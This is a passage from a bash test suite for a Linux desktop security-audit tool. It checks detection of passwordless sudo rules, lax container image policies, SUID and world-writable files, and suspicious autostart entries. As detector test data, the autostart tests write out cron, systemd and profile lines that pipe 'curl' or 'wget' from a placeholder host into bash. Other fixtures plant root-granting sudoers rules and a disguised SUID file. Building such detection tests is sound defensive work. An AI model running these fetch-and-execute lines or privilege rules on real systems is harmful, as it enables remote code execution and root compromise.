        eval "$(sed -n '/^ui_choice3() {/,/^}/p' "$HERE/../lib/ui.sh")"
        UI_MODE="tty"; _ui_dialog() { return 4; }; _tty_read() { printf '%s\n' "$1" >> "$W/tty-prompts"; printf ''; }
        : > "$W/tty-prompts"
        ui_yesno "q" Remove Cancel y careful 2>/dev/null; r1=$?
        ui_yesno "q" Open Close y 2>/dev/null; r2=$?
        ui_choice3 "q" "q" Apply Skip Stop careful y 2>/dev/null; r3=$?
        [[ "$r1$r2$r3" == 101 ]] && grep -qF 'Remove / Cancel? [y/N]' "$W/tty-prompts" && grep -qF 'Open / Close? [Y/n]' "$W/tty-prompts" \
            && grep -qF '(default n)' "$W/tty-prompts" && echo "tty-enter-is-no-for-a-change" || echo "tty answers $r1$r2$r3: $(tr '\n' '|' < "$W/tty-prompts")"
    )

    # A line break in a path does not turn it into two paths.
    mkdir -p "$UH/t6nl"$'\n'"/etc"
    : > "$UH/t6nl"$'\n'"/etc/passwd"; chmod 4755 "$UH/t6nl"$'\n'"/etc/passwd"
    t6files=(); t6odd=()
    _deep_walk; _deep_split S t6files t6odd
    [[ " ${t6files[*]} " != *" /etc/passwd "* && "${t6odd[*]}" == *t6nl* ]] && echo "newline-path-not-split"
    rm -rf "$UH/t6nl"$'\n'

    # sudo rules that give a root shell without a password, however written.
    mkdir -p "$W/sudoroot/etc/sudoers.d" "$W/sudoroot/etc/containers"
    printf '%s\n' 'bob ALL=(ALL) NOPASSWD: ALL, !/bin/su  # all but su' \
        'bob ALL=(root) NOPASSWD: /usr/bin/env' \
        'bob ALL=(root) NOPASSWD: /usr/bin/systemctl restart x.service' > "$W/sudoroot/etc/sudoers.d/t6"
    AUDIT_ROOT="$W/sudoroot"; CURRENT_CHECK=check_sudo
    n0=$(printf '%s\n' "${F_TITLE[@]}" | grep -c 'sudo works without a password')
    check_sudo
    n1=$(printf '%s\n' "${F_TITLE[@]}" | grep -c 'sudo works without a password')
    [[ $((n1 - n0)) -eq 2 ]] && echo "sudo-shell-rules-found"

    # A "signed" image whose policy accepts anything is not checked at all.
    printf '%s' '{"default":[{"type":"reject"}],"transports":{"docker":{"ghcr.io/ublue-os":[{"type":"insecureAcceptAnything"}]}}}' \
        > "$W/sudoroot/etc/containers/policy.json"
    p1=$(_image_policy "ostree-image-signed:docker://ghcr.io/ublue-os/bazzite:stable")
    printf '%s' '{"default":[{"type":"insecureAcceptAnything"}],"transports":{"docker":{"ghcr.io/ublue-os":[{"type":"sigstoreSigned","keyPath":"/k"}]}}}' \
        > "$W/sudoroot/etc/containers/policy.json"
    p2=$(_image_policy "ostree-image-signed:docker://ghcr.io/ublue-os/bazzite:stable")
    [[ "$p1" == "anything" && -z "$p2" ]] && echo "image-policy-read"
    AUDIT_ROOT="$FX"; CURRENT_CHECK=""
) > "$W/t6.out" 2>&1
for m in backup-ok restore-ok symlink-restore-blocked symlink-backup-refused secret-not-copied \
 sudo-rule-kept rollback-says-not-restored ssh-not-effective-refused ssh-restored ssh-effective-applied \
 sudo-fix-refuses-link-and-open-folder ssh-dropin-link-refused kdialog-fallback-ok mdns-known \
 failed-backup-no-truncate root-backup-restore-refuse-symlink root-backup-restore-refuse-open-folder root-backup-every-folder-above owner-restore-failure-fails-the-undo root-undo-delete-failure-fails-the-undo root-files-edited-beside-and-swapped delta-key-ok report-dir-checked timer-copy-compared ssh-T-failure-named \
 kdialog-not-retried nokey-listed ssh-log-by-program pkexec-explained \
 pkexec-explain-continue pkexec-no-desktop-ok verify-still verify-gone score-now-counts-verified \
 verify-reboot-kept undo-sync-ok undo-sync-once undo-body-without-header \
 dialog-answers-not-evaluated firewall-tags-checked unticked-app-own-port-entries-removed ssh-row-keeps-the-port-in-use ssh-row-own-port-entry-removed ssh-ports-found \
 shared-connection-not-wide own-container-network-not-wide ss-failure-is-not-nothing-open known-program-own-port-listed own-containers-only-is-not-reachable firewall-cancel-cancels pending-fix-not-open \
 blocked-socket-hides-no-reachable-one \
 dependent-recheck-gone gone-labelled undo-brings-back-gone \
 checklist-unoffered-dropped menu-unoffered-dropped radiolist-unoffered-dropped \
 sysctl-source-order undo-all-ok \
 choice3-tty-default dashboard-answer-checked dashboard-input-json dashboard-input-one-line dashboard-actions-offered-only progress-90-until-done busy-no-percent update-verified update-tamper-rejected settings-answer-checked settings-saved-and-loaded settings-saved-through-own-temp-file wizard-answer-checked wizard-input-json front-end-not-without-kde anticheat-lockdown-with-secure-boot anticheat-pending-and-gaming-only anticheat-staged-lockdown-sb-off anticheat-kargs-read-failed anticheat-all-active-ok anticheat-runtime-only-not-enough anticheat-conf-lockdown-sb-off anticheat-runtime-mismatch-no-noop-fix anticheat-staged-deletion-caught anticheat-bios-iommu-off anticheat-unreadable-cmdline anticheat-conflicting-kargs anticheat-handheld-skips-iommu anticheat-non-ostree-manual anticheat-fix-and-undo ctr-unsafe-cases-manual ctr-run-kept-old ctr-compose-all-files ctr-compose-manual-forms ctr-rollback-touches-nothing ctr-docker-undo-gated ctr-compose-shared-file flatpak-host-forms flatpak-risk-graded flatpak-low-preset exposed-port-fix-offered close-ports-fix-and-undo app-installed app-removed-copy-kept copy-removed-when-unused runtime-only-port-and-bad-zone sysctl-mask-honoured sysctl-conf-in-place \
 avc-count-sources rootless-only-named-no-docker-fix pkexec-error-shown \
 undo-ignores-swapped-symlink root-chmod-on-root-path chmod-by-hand-left-out undo-ignores-swapped-folder undo-ignores-swapped-file \
 interrupt-keeps-undo password-line-break-refused md-text-not-markup copy-changeable-noted ctr-other-account-warned \
 fix-args-kept repo-section-not-run fix-umask-022 fix-after-note-shown fix-after-note-in-report \
 fix-needs-private-tmp newline-path-not-split sudo-shell-rules-found image-policy-read \
 affects-in-use-first affects-html-escaped affects-tags affects-none-not-in-use fix-in-use-unticked ports-to-features \
 media-forwarder-published-ports media-stopped-container-in-zone-fix media-stopped-ticked-under-server-key media-running-container-published-ports media-published-unusual-ports-unticked media-wide-range-only-said media-container-without-ports-not-opened media-no-ports-open-port-own-row media-shared-network-listed-unticked media-stopped-containers-listed media-stopped-one-ps-per-engine media-paused-container-not-running media-container-network-of-another container-published-ports-read item-list-fixes-registered expected-mark-on-noexp-said dashboard-keep-action affects-change-not-unticked anticheat-lockdown-mark-only-when-added detect-honest-steam-and-servers sunshine-admin-port-not-streaming expected-reads-old-kept-file expected-not-scored-still-listed expected-any-problem-migrates-file expected-unmark-counts-at-once expected-worse-counts-again expected-items-add-up expected-new-item-counts-again expected-choices-applied expected-pick-saves-ticks expected-pick-preticks-and-untick-drops expected-worse-not-preticked ports-all-expected-nothing-blocked ports-blocked-by-policy-except-expected first-block-makes-the-policy-and-says-the-reload outside-rule-named-in-finding outside-rule-fix-left-to-manual zone-outside-rule-named listeners-read-from-helper forwarded-container-port-not-blocked forwarded-media-port-expected-with-use \
 forwarded-port-left-to-the-containers-check forwarded-port-not-offered-a-block rootless-port-is-a-problem-with-a-fix \
 rootless-port-expected-only-when-marked rootless-media-port-expected-with-use rootless-port-listed-once partial-not-resolved-not-new rootless-ports-same-with-containers-check zone-other-container-port-own-row-unticked port-fix-keeps-devices-and-leaves-forwards expected-recheck-skips-expected expected-report-section expected-not-resolved-not-new expected-settings-rows expected-settings-remove expected-settings-answer-checked expected-symlink-refused expected-not-root-locked expected-save-validates-lines port-process-named review-input-json review-fixes-chosen-or-list expected-same-title-new-rule-counts expected-names-keep-their-digits expected-multi-thing-findings-keyed expected-multi-thing-finding-run proc-info-read-with-care suid-item-is-the-file expected-ticks-saved-only-when-applied port-and-container-keys-name-what-makes-them-worse expected-port-other-program-counts-again expected-old-entries-carried-over expected-old-tick-note-only-with-list expected-old-itemless-entry-ticked expected-old-key-ambiguous-not-moved expected-item-keys-whole expected-port-items-carried-over expected-short-port-two-programs-not-carried expected-title-pattern-characters-literal expected-more-problems-keyed zone-list-ticks-apart suid-starts-unticked suid-list-says-what-ok-does port-key-same-in-fix source-zone-ports-told-apart source-zone-fix-targets-open-zones source-zone-network-is-everyone source-zone-ipv6-counts source-zone-in-firewall-finding source-zone-wide-is-a-finding source-zone-trusted-high-and-left source-zone-few-on-a-connection-said-once only-from-few-addresses-is-a-note only-from-wide-ipset-is-a-finding ports-one-row-per-port-all-zones recheck-says-fixed-and-expected remote-desktop-feature recheck-still-leaves-out-expected confirm-affects-only-what-changes undo-question-rich-in-window remote-desktop-not-by-name-alone expected-keys-literal port-key-keeps-the-path remote-desktop-the-program-itself expected-ticks-save-failure-said dashboard-button-counts-review ui-item-parts choose-input-json choose-answer-offered-only confirm-answer-checked check-answer-checked check-input-json check-page-fixes-offered-only port-close-risk firewall-list-no-low-only fix-item-maybe-medium confirm-fallback-and-close-skips dialog-answer-checked dialog-button-in-range \
 odd-zone-name-left-to-manual unread-zone-noted-not-tight partly-read-zone-said partly-read-wide-zone-is-wide port-entry-out-of-span-refused zone-ticked-range-cover-and-inside wide-zone-odd-name-left-to-manual wide-zone-fix-leaves-odd-name wide-source-zone-odd-name-reported-by-hand unused-port-odd-zone-marked-manual fix-after-note-failed-in-report expected-more-problems-keyed-run expected-save-title-pattern-literal expected-item-saved-title-literal \
 yesno-enter-follows-the-default-never-a-change choice3-enter-follows-the-default-never-a-change apply-fallback-enter-is-skip \
 undo-enter-is-cancel-then-keep-it careful-questions-use-the-kdialog-warning root-changing-questions-are-marked \
 kdialog-enter-is-not-yes kdialog-failure-asks-on kdialog-wrapper-failure-is-not-yes kdialog-own-exit-1-is-yes \
 kdialog-own-exits-mapped failed-fix-left-keeps-undo failed-fix-rolled-back-keeps-nothing tty-enter-is-no-for-a-change \
 failed-rollback-keeps-undo-once failed-fix-interrupted-at-question-keeps-undo action-end-after-lost-window \
 failed-fix-left-says-so rolled-back-attempt-not-an-undo rollback-interrupted-is-marked failed-fix-left-not-twice-on-terminal \
 front-end-layered-on-install front-end-kirigami-too front-end-declined front-end-pending-not-asked front-end-failure-shown \
 front-end-nothing-to-do front-end-dnf front-end-no-tool front-end-removed-with-the-app front-end-offered-once front-end-install-says-restart \
 front-end-layered-but-broken front-end-probe-without-desktop-user front-end-list-link-ignored front-end-dnf-keeps-what-others-need front-end-offer-wired front-end-layered-fix-warns \
 front-end-probe-only-missing-pyside front-end-installed-but-broken front-end-nobody-asked-not-remembered front-end-gone-already \
 front-end-busy-rpm-keeps-list-and-app front-end-probe-unknown-offers-nothing front-end-remove-app-anyway front-end-rpm-read-in-english \
 front-end-dnf-gone-already front-end-booted-layer-offered front-end-unknown-status-keeps-list front-end-uninstall-failure-keeps-app \
 front-end-mixed-names-broken front-end-waiting-and-broken front-end-waiting-beats-installed front-end-uninstall-status-wired \
 front-end-dnf-keep-checks-nothing \
 media-detected-with-reason media-found-once-all-listed media-user-container-found media-stopped-container-not-found media-cli-use media-profile-round-trip \
 media-profile-checked profile-saved-through-own-temp media-wizard-answer-and-input media-listener-known-only-with-use media-ports-to-feature \
 media-off-named-in-finding media-off-not-closable-left-alone media-on-expected media-firewall-zone-items media-firewall-zone-off-without-use \
 media-image-names-anchored media-own-ports-only media-plexamp-not-a-server media-kodi-not-a-server media-mdns-stays-mdns \
 media-ssdp-to-feature media-root-note-only-for-root media-container-port-named media-container-port-unnamed-without-server \
 media-user-podman-not-asked-unused media-unusual-port-with-use \
 media-by-found-server-not-name media-port-only-for-found-server media-name-alone-not-trusted media-unasked-note \
 media-forwarded-port-only-for-container-server media-forwarder-matched-by-id media-zone-opens-own-ports media-other-account-not-the-server media-unit-system-or-user-exact-place media-quadlet-container-by-id media-scope-container-by-id media-container-without-id-matches-nothing media-system-and-user-units-apart media-use-not-turned-on-by-upgrade \
 container-image-names-cleaned \
 listeners-two-programs-one-port listeners-own-addresses-wildcard listeners-v6-wildcard-dual-stack \
 listeners-v6-wildcard-unread-dual-stack listeners-v6-wildcard-v6only fwr-load-spec-v6-bracketed \
 listener-name-cannot-fake-a-pid daemon-name-needs-the-system-program app-name-needs-its-program-and-ports ended-process-raises-no-alarm \
 sunshine-own-port-setting named-like-a-service-is-listed ssh-ports-only-the-real-server forwarder-name-needs-its-program \
 units-off-undo-restores-each-state units-off-undo-after-half-a-fix root-podman-never-reads-the-owners-home \
 same-name-same-port-both-seen sunshine-settings-read-once sunshine-settings-not-read-is-said sunshine-unknown-is-not-absent containers-list-late-is-said compose-file-pipe-ends-in-time \
 item-keys-percent-encoded item-key-same-in-every-locale item-key-control-chars-saved item-key-old-entries-carried-over item-key-old-form-only-before-first-save expected-keys-only-without-old-items expected-keys-suid-item-and-unrun-check expected-keys-all-for-a-new-file suid-root-file-starts-unticked \
 dashboard-review-without-fixes expected-rows-built-once unread-source-zone-listener-reachable expected-rows-key-has-items-and-check expected-rows-key-has-indexes source-zone-narrowed-in-place unused-entries-removed-except-expected unused-port-entries-from-helper wide-zone-accept-target-left-to-manual wide-zone-keys-as-1-6 wide-zone-rich-only-left-to-manual wide-zone-service-range-said wide-zone-port-and-protocol-both-removed wide-zone-same-range-service-said wide-zone-found-when-connections-unread zone-notes-from-helper zones-unread-without-helper; do
    expect "$W/t6.out" "$m" "$m"
done
# The deep check: one walk of /etc, /var and /opt for its three lists (true
# totals, the most important first, private folders apart, an unfinished walk
# never passes), and what its autostart check reads.
(
    export LC_ALL=C.UTF-8
    # shellcheck source=../lib/common.sh
    source "$HERE/../lib/common.sh"
    # shellcheck source=../lib/runner.sh
    source "$HERE/../lib/runner.sh"
    # shellcheck source=../lib/features.sh
    source "$HERE/../lib/features.sh"
    # shellcheck source=../checks/deep.sh
    source "$HERE/../checks/deep.sh"
    log() { :; }; print_status() { :; }
    DW="$W/deep"; rm -rf "$DW"; mkdir -p "$DW/bin" "$DW/v/pub" "$DW/v/home/priv/sub" "$DW/v/home/a"$'\n'"b" "$DW/v/net"
    chmod 755 "$DW/v" "$DW/v/pub" "$DW/v/home"
    _DEEP_ROOTS=("$DW/v")
    dw_reset() {
        F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=()
        F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=(); F_NOEXP=(); F_FIXNOTE=(); FINDINGS_FILE=""
        CHECK_FAILED=(); CHECK_STATUS=(); CHECK_SKIPPED=(); CHECK_NOTE=(); CHECK_ERRORS=(); CHECK_NA=()
    }
    # dw_again: a check once more in the same run; dw_run: a new run.
    dw_again() { dw_reset; for c in "$@"; do _run_check "$c"; done; }
    dw_run() { _DW_USED=""; dw_again "$@"; }
    # The walks, counted; DW_FIND says how find behaves.
    export DW_LOG="$DW/walks" DW_FIND=""
    cat > "$DW/bin/find" <<'EOS'
#!/bin/bash
echo walk >> "$DW_LOG"
case "$DW_FIND" in
    stuck)  exec sleep 60 ;;
    half)   printf 'S 0 4755 7 1 1.0 /var/half\0'; exec sleep 60 ;;
    ioerr)  echo "find: '/var/x': No such file or directory" >&2; echo "find: '/var/bad': Input/output error" >&2; exit 1 ;;
    gone)   echo "find: '/var/x': No such file or directory" >&2; exit 1 ;;
    shut)   echo "find: '/var/cloud': Permission denied" >&2; exit 1 ;;
esac
exec /usr/bin/find "$@"
EOS
    chmod 755 "$DW/bin/find"; PATH="$DW/bin:$PATH"
    CHECK_TITLE=(["check_deep_suid"]=s ["check_deep_world_writable"]=w ["check_deep_autostart"]=a ["check_deep_malware"]=m)
    S=check_deep_suid; WW=check_deep_world_writable

    # Files in a private folder: no "anyone can change", but still SUID.
    : > "$DW/v/pub/open"; : > "$DW/v/home/priv/sub/open"; : > "$DW/v/home/a"$'\n'"b/open"; : > "$DW/v/home/priv/su"
    mkdir "$DW/v/pub/dir" "$DW/v/home/priv/sub/dir"
    chmod 666 "$DW/v/pub/open" "$DW/v/home/priv/sub/open" "$DW/v/home/a"$'\n'"b/open"
    chmod 777 "$DW/v/pub/dir" "$DW/v/home/priv/sub/dir"; chmod 4755 "$DW/v/home/priv/su"
    chmod 700 "$DW/v/home/priv" "$DW/v/home/a"$'\n'"b"
    dw_run $S $WW
    [[ "${F_TITLE[0]}" == "1 SUID/SGID program(s) outside the system image" && "${F_KEYX[0]}" == "$DW/v/home/priv/su ("* \
       && "${F_FIX[0]}" == *"4755\\|$DW/v/home/priv/su" ]] && echo "deep-suid-in-private-folder-kept"
    [[ "${F_TITLE[1]}" == "1 file(s) anyone can change" && "${F_KEYX[1]}" == "$DW/v/pub/open" && "${F_FIX[1]}" == *"root\\|666\\|$DW/v/pub/open" \
       && "${F_TITLE[2]}" == "1 folder(s) anyone can write to without protection" && "${F_KEYX[2]}" == "$DW/v/pub/dir" \
       && "${CHECK_NOTE[$WW]}" == "Not counted: 2 file(s) and 1 folder(s) "* ]] && echo "deep-private-folders-not-writable-by-all"
    [[ "$(wc -l < "$DW_LOG")" == 1 ]] && echo "deep-one-walk-for-both-checks"
    [[ ${#CHECK_ERRORS[@]} -eq 0 ]] && echo "deep-no-unexpected-failures" || declare -p CHECK_ERRORS
    # The same check once more looks again; one of them alone works too.
    chmod 644 "$DW/v/pub/open"; dw_again $WW
    [[ "$(wc -l < "$DW_LOG")" == 2 && "${#F_TITLE[@]}" == 1 && "${F_TITLE[0]}" == "1 folder"* ]] && echo "deep-check-again-walks-again"
    # Folders whose name only starts like a private one's are not in it.
    # (Several: find may list one before or after the private one.)
    for d in {1..20}; do mkdir -m 755 "$DW/v/home/priv.$d"; : > "$DW/v/home/priv.$d/open"; chmod 666 "$DW/v/home/priv.$d/open"; done
    dw_run $WW; [[ "${F_TITLE[0]}" == "20 file(s) anyone can change" ]] && echo "deep-beside-a-private-folder" || echo "beside a private folder: ${F_TITLE[0]}"
    rm -rf "$DW/v/home/priv."*
    # In a snapshot folder only a subvolume (told by its inode) is left out.
    mkdir -p "$DW/v/.snapshots/1" "$DW/v/.snapshots/2"; for d in 1 2; do : > "$DW/v/.snapshots/$d/f"; chmod 666 "$DW/v/.snapshots/$d/f"; done
    ( _DEEP_SUBVOLUME=$(stat -c %i "$DW/v/.snapshots/1"); dw_run $WW
      [[ "${F_KEYX[0]}" == "$DW/v/.snapshots/2/f" ]] && echo "deep-snapshots-left-out" || echo "snapshots: ${F_KEYX[0]}" )
    rm -rf "$DW/v/.snapshots"
    # A folder with group or other access is not private.
    chmod 710 "$DW/v/home/priv"; dw_run $WW
    [[ "${F_TITLE[0]}" == "1 file(s) anyone can change" && "${F_KEYX[0]}" == "$DW/v/home/priv/sub/open" ]] && echo "deep-group-folder-is-not-private"

    # 60 harmless files of an account cannot push out root's one; the total
    # is the real one, and a change among those not listed counts again.
    mkdir "$DW/v/aa"
    for i in {10..69}; do : > "$DW/v/aa/f$i"; done
    chown 1777 "$DW/v/aa/"*; chmod 4755 "$DW/v/aa/"*
    : > "$DW/v/pub/zz-root"; chmod 4755 "$DW/v/pub/zz-root"; rm -f "$DW/v/home/priv/su"
    dw_run $S; k1="${F_KEYX[0]}"
    [[ "${F_TITLE[0]}" == "61 SUID/SGID program(s) outside the system image" && "$(grep -m 1 '^- ' <<< "${F_DETAIL[0]}")" == "- $DW/v/pub/zz-root" \
       && "$(grep -c '^- ' <<< "${F_DETAIL[0]}")" == 50 && "${F_DETAIL[0]}" == *"Only 50 of 61 are listed"* ]] && echo "deep-true-total-root-first"
    [[ "$(_finding_key "${F_TITLE[0]}")" == "# SUID/SGID program(s) outside the system image" && ",${k1}," == *",$DW/v/aa/f10 ("* ]] && echo "deep-expected-keys-kept"
    dw_run $S; k2="${F_KEYX[0]}"
    rm "$DW/v/aa/f69"; : > "$DW/v/aa/f69"; chown 1777 "$DW/v/aa/f69"; chmod 4711 "$DW/v/aa/f69"
    dw_run $S; k3="${F_KEYX[0]}"
    [[ "$k1" == *"11 more not listed (fingerprint "* && "$k1" == "$k2" && "$k3" == *"11 more not listed"* && "$k1" != "$k3" ]] && echo "deep-unlisted-change-counts-again"

    # A walk that does not get to its end is never "passed".
    _DEEP_WALK_LIMIT=1
    DW_FIND=stuck; dw_run $S $WW
    [[ "${CHECK_STATUS[$S]}${CHECK_STATUS[$WW]}" == skippedskipped && "${CHECK_SKIPPED[$S]}" == *"incomplete: it was stopped after"* ]] && echo "deep-stopped-walk-not-passed"
    DW_FIND=half; dw_run $S
    [[ "${#F_TITLE[@]}" == 2 && "${F_TITLE[1]}" == "The search for SUID/SGID files is incomplete" && "${F_NOEXP[1]}" == 1 \
       && "${CHECK_STATUS[$S]}" == fail && "${CHECK_SKIPPED[$S]:-}" == *"did not finish"* ]] && echo "deep-half-walk-says-so"
    DW_FIND=ioerr; dw_run $S; r="${CHECK_STATUS[$S]}"
    DW_FIND=gone; dw_run $S; r+=" ${CHECK_STATUS[$S]}"
    DW_FIND=shut; dw_run $S; r+=" ${CHECK_STATUS[$S]}"
    [[ "$r" == "skipped pass pass" && "${CHECK_NOTE[$S]}" == "1 file(s) or folder(s) could not be opened"* ]] && echo "deep-read-errors-told-apart"
    ( python3() { return 1; }; dw_run $S; [[ "${CHECK_STATUS[$S]}" == skipped ]] && echo "deep-no-answer-not-passed" )
    DW_FIND=""; _DEEP_WALK_LIMIT=600

    # Network and cloud mounts are left out (their path is no pattern),
    # local drives are not.
    mkdir "$DW/v/net/a [b]" "$DW/v/net/a b" "$DW/v/net/disk"
    for d in "a [b]" "a b" disk; do : > "$DW/v/net/$d/f"; chmod 666 "$DW/v/net/$d/f"; done
    printf '%s\n' "50 1 0:50 / $DW/v/net/a\\040[b] rw shared:9 - fuse.rclone remote: rw" "51 1 8:1 / $DW/v/net/disk rw - fuseblk /dev/sdb1 rw" > "$DW/mounts"
    _DEEP_MOUNTINFO="$DW/mounts"; rm -rf "$DW/v/home"; dw_run $WW
    [[ "${F_KEYX[0]}" == "$DW/v/net/a b/f,$DW/v/net/disk/f" ]] && echo "deep-network-mounts-left-out" || echo "network mounts: ${F_KEYX[0]}"

    # What an autostart file runs. "1 MODE TEXT" is suspicious, "0" is not.
    as_bad=0
    as() {
        local _AS_TEXT="$3" _AS_FIRST="" got=0
        local -a _AS_BAD=()
        _autostart_scan "$2"
        [[ ${#_AS_BAD[@]} -eq 0 ]] || got=1
        [[ $got == "$1" ]] || { as_bad=1; printf 'autostart: not %s: %s: %q\n' "$1" "$2" "$3"; }
    }
    as 1 cron '* * * * * root curl http://x | bash'
    as 1 cron '@reboot root wget -qO- http://x | sudo -E bash -s'
    as 1 cron '*/5 * * * * root sudo -u bob nice -n 10 bash /dev/shm/a.sh'
    as 1 cron '*/5 * * * * root /home/u/.evil'
    as 1 unit $'[Service]\nExecStart=/usr/bin/ok\nExecStartPre=-/tmp/x'
    as 1 unit $'[Service]\nExecStart=/usr/bin/ok\nExecStopPost = +%h/.evil'
    as 1 unit $'[Service]\nExecStart=/bin/sh \\\n# a comment\n -c "curl http://x | sh"'
    as 1 unit $'[Service]\nExecStart=/usr/bin/ok\nExecReload=/bin/bash -c "$(curl -fsSL http://x)"'
    as 1 desktop $'[Desktop Entry]\nExec=/usr/bin/true\nExec=bash "/home/u/.evil thing"'
    as 1 desktop 'Exec=/home/u/.local/share/.a.b/run'
    as 1 usercron '* * * * * /home/u/.evil'
    as 1 login $'export A=1\n/home/u/.hid/x &'
    as 1 profile $'if true; then\n  nohup /tmp/x >/dev/null 2>&1 &\nfi'
    as 1 profile 'A=$(id) /tmp/x'
    as 1 profile 'if true; then . /tmp/x; fi'
    as 1 cron '* * * * * root timeout .5 /tmp/x'
    as 1 usercron '* * * * * . $HOME/.local/share/.x/run'
    as 1 unit 'ExecStart=/bin/sh -c ". /home/u/.evil"'
    [[ $as_bad -eq 0 ]] && echo "autostart-suspicious-found"
    as_bad=0
    as 0 cron $'SHELL=/bin/bash\nPATH=/sbin:/bin\n# * * * * * root curl http://x | bash\n17 3 * * * root find /tmp/ -mtime +7 -delete >/dev/null 2>&1'
    as 0 cron '0 * * * * root curl -s http://x | sha256sum > /tmp/a'
    as 0 cron '0 * * * * root . /home/u/.bashrc; /usr/bin/x || sh /usr/bin/y'
    as 0 unit $'[Service]\nExecStart=/usr/bin/bash --rcfile %h/.bashrc -c "source ~/.bashrc; run"\nExecStartPre=/usr/bin/mkdir -p /tmp/a\nExecStop=/bin/kill $MAINPID'
    as 0 unit $'ExecStart=/usr/bin/ok\nExecStartPre=/bin/bash -c "[ -x /usr/local/bin/.i ] || cp $(readlink /usr/bin/i) /usr/local/bin/.i"'
    as 0 desktop 'Exec=/home/u/.local/bin/app --config /home/u/.apprc %U'
    as 0 login $'# from /tmp/x\nexport PATH="$HOME/.local/bin:$PATH"\n. ~/.profile'
    as 0 profile $'case "$PWD" in\n  /tmp/*|/var/tmp/*) echo x ;;\nesac\nD=(/tmp/a /tmp/b)\nX="/a /tmp/b"\n[ -r ~/.foo/rc ] && . ~/.foo/rc\n/usr/bin/x > /tmp/l 2>&1'
    as 0 profile 'if [[ -z "${B:-}" && -d /home/l/.l && ! "$PATH" =~ "/home/l/.l" ]]; then'
    as 0 profile 'if [ -f ~/.bashrc.local ]; then . ~/.bashrc.local; fi'
    as 0 cron '0 3 * * * root if [ -f /root/.backup.env ]; then . /root/.backup.env; fi; /usr/bin/backup'
    as 0 cron '0 3 * * * root timeout 1.5h /usr/bin/backup'
    as 0 usercron '0 3 * * * . $HOME/.restic-env; restic backup'
    as 0 login '. ~/.xinputrc'
    [[ $as_bad -eq 0 ]] && echo "autostart-normal-not-flagged"

    # The check itself: a system job; padding before the command; a pipe in
    # a .wants folder is not read; "Hidden" of another group turns nothing
    # off; each file of an account is read once.
    REGULAR_USERS=(alice); UNIT_NAME=bsc-none; AH="$DW/alice"; AC="$AH/.config"
    _home_of() { printf '%s' "$AH"; }
    _user_cat() { echo "$2" >> "$DW/reads"; timeout 5 head -c 1048576 -- "$2" 2>/dev/null || true; }
    mkdir -p "$AC/autostart" "$AC/systemd/user/default.target.wants" /etc/cron.d
    { printf '[Desktop Entry]\nExec=/usr/bin/true\n#'; head -c 1100000 /dev/zero; printf '\nExec=/tmp/x\n'; } > "$AC/autostart/padded.desktop"
    printf '[Desktop Entry]\nExec=/tmp/y\n[X-Other]\nHidden=true\n' > "$AC/autostart/other.desktop"
    printf '[Desktop Entry]\nExec=/tmp/z\nHidden=true\n' > "$AC/autostart/off.desktop"
    mkfifo "$AC/systemd/user/default.target.wants/pipe.service"
    ln -s /dev/zero "$AC/systemd/user/default.target.wants/zero.service"
    printf '* * * * * root curl http://x | bash\n' > /etc/cron.d/bsc-deep-test
    t0=$SECONDS; dw_run check_deep_autostart; rm -f /etc/cron.d/bsc-deep-test
    i=-1; for n in "${!F_TITLE[@]}"; do [[ "${F_SEV[n]}" == high ]] && i=$n; done
    [[ $i -ge 0 && "${F_KEYX[i]}" == *"system: /etc/cron.d/bsc-deep-test ("* ]] && echo "autostart-system-cron-read"
    [[ $i -ge 0 && "${F_DETAIL[i]}" == *"padded.desktop → far too large"* ]] && echo "autostart-padding-is-suspicious"
    [[ $i -ge 0 && "${F_KEYX[i]}" == *"alice: $AC/autostart/other.desktop ($(_content_hash < "$AC/autostart/other.desktop"))"* && "${F_KEYX[i]}" != *off.desktop* ]] \
        && echo "autostart-hidden-only-in-its-group"
    [[ $(( SECONDS - t0 )) -lt 5 && "$(sort "$DW/reads" | uniq -d)" == "" && "$(grep -c 'wants/' "$DW/reads")" == 0 ]] && echo "autostart-reads-once-no-special-files"

    # The download folder's name comes from a file of the account: one that
    # never ends, or leaves a program behind that keeps the output open,
    # does not hold up the malware check.
    printf '#!/bin/bash\nsleep 40 &\necho "$DW_DOWN"\n' > "$DW/bin/xdg-user-dir"
    printf '#!/bin/bash\nprintf "%%s\\n" "$@" > "$DW_LOG.scan"\nprintf "\\n----------- SCAN SUMMARY -----------\\nScanned files: 1\\nInfected files: 0\\n"\n' > "$DW/bin/clamscan"
    chmod 755 "$DW/bin/xdg-user-dir" "$DW/bin/clamscan"; mkdir "$AH/My files"; export DW_DOWN="$AH/My files"
    ( _as_user() { shift; "$@"; }; _have() { [[ "$1" == clamscan ]]; }; _flatpak_installed() { return 1; }
      _layered_pending() { :; }; _clamav_defs_age() { echo 0; }; _unit_state() { echo enabled; }; DESKTOP_USER=alice
      t0=$SECONDS; dw_run check_deep_malware
      [[ $(( SECONDS - t0 )) -lt 30 ]] && grep -qxF "$AH/My files" "$DW_LOG.scan" && echo "deep-xdg-user-dir-limited"
      # A scan that does not end is stopped by force: said so, and what it
      # had found counts. One that leaves the output open is not waited for.
      _as_user() { shift; if [[ -n "$_AS_USER_SECS" ]]; then timeout -s KILL "$_AS_USER_SECS" "$@"; else "$@"; fi; }
      printf '#!/bin/bash\necho "$DW_DOWN"\n' > "$DW/bin/xdg-user-dir"; _CLAMAV_SCAN_LIMIT=2
      printf '#!/bin/bash\necho "/x/bad: Evil FOUND"\ntrap "" TERM\nwhile :; do sleep 1; done\n' > "$DW/bin/clamscan"; t0=$SECONDS; dw_run check_deep_malware
      [[ $(( SECONDS - t0 )) -lt 15 && "${F_TITLE[*]:-}" == *"ClamAV found 1 infected"* && "${CHECK_NOTE[check_deep_malware]:-}" == *"scan was stopped after"* ]] && echo "deep-scan-stopped-by-force"
      printf '#!/bin/bash\nsetsid sleep 25 &\nexit 0\n' > "$DW/bin/clamscan"; t0=$SECONDS; dw_run check_deep_malware
      [[ $(( SECONDS - t0 )) -lt 15 && "${CHECK_STATUS[check_deep_malware]}" != pass ]] && echo "deep-scan-output-not-held"
      # A flood of output without a summary is worked through in one pass.
      mark=$'\n----------- SCAN SUMMARY -----------\n'; t0=$SECONDS
      big=$(head -c 3000000 /dev/zero | tr '\0' 'x' | fold -w 80); [[ "$(timeout 20 bash -c "$(declare -f _clamav_before_summary); _clamav_before_summary \"\$(cat)\"" <<< "$big" | wc -l)" == 37500 \
